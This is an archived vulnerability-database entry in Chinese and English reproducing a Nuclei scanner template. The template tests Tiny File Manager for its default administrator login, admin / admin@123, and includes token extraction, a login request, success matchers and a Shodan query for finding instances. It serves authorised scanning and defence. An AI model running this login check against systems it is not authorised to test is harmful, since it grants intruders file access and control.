---
title: 'tiny-filemanager-default-login: Tiny File Manager - Default Login'
cve: ''
severity: 高危
type: ''
vendor: tinyfilemanager_project
product: Tiny File Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tiny-file-manager-default-login.yaml
biupoc_url: https://poc.biu.life/ti/_86A-AmUQfLKemushTHOLBw9s6WWAfsUzbTkO-Xzbgl6ClYE3r-7D9Y7mu9M4obqMd8-C1rls19YhINbVSFQts4NUz_WZKVuE-NPXA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tiny-file-manager-default-login.yaml
- https://github.com/prasathmani/tinyfilemanager/wiki/Security-and-User-Management
- https://www.tenable.com/plugins/was/114973
- https://tinyfilemanager.github.io/
- https://s4e.io/tools/tiny-file-manager-default-login-scanner
- https://github.com/prasathmani/tinyfilemanager
- https://medium.com/@Poiint/htb-soccer-write-up-6c37a34f22d4
- https://www.youtube.com/watch?v=Rt0m-mp_ZLQ
- https://codeberg.org/handy/tinyfilemanager
- https://medium.com/@johnniketas/hackthebox-soccer-4a0b91988d15
---

# tiny-filemanager-default-login: Tiny File Manager - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_86A-AmUQfLKemushTHOLBw9s6WWAfsUzbTkO-Xzbgl6ClYE3r-7D9Y7mu9M4obqMd8-C1rls19YhINbVSFQts4NUz_WZKVuE-NPXA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tiny File Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tiny File Manager contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: tiny-filemanager-default-login

info:
  name: Tiny File Manager - Default Login
  author: shelled
  severity: high
  description: Tiny File Manager contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://github.com/prasathmani/tinyfilemanager
    - https://tinyfilemanager.github.io/docs/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:tinyfilemanager_project:tinyfilemanager:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: html:"Tiny File Manager"
    product: tinyfilemanager
    vendor: tinyfilemanager_project
  tags: default-login,tiny,filemanager,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        fm_usr={{user}}&fm_pwd={{pass}}&token={{token}}
      - |
        GET /?p= HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - admin@123
    skip-variables-check: true
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'admin'
          - 'You are logged in'
          - 'Tiny File Manager'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: token
        part: body
        regex:
          - '([a-f0-9]{64})'
        internal: true
# digest: 4a0a00473045022030caa45ee44e5f9068b7be963a6d66d45d71b9b520efeaf89d0bba36e8340e78022100cc7c8ce845b6537b1c576c6fb645e8a5c81b206b33f1b15da10ebcba152c513b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tiny-filemanager-default-login-tiny-file-manager-default-login.yaml`](../../pocs/2025/2025_tiny-filemanager-default-login-tiny-file-manager-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tiny-file-manager-default-login.yaml
- https://github.com/prasathmani/tinyfilemanager/wiki/Security-and-User-Management
- https://www.tenable.com/plugins/was/114973
- https://tinyfilemanager.github.io/
- https://s4e.io/tools/tiny-file-manager-default-login-scanner
- https://github.com/prasathmani/tinyfilemanager
- https://medium.com/@Poiint/htb-soccer-write-up-6c37a34f22d4
- https://www.youtube.com/watch?v=Rt0m-mp_ZLQ
- https://codeberg.org/handy/tinyfilemanager
- https://medium.com/@johnniketas/hackthebox-soccer-4a0b91988d15
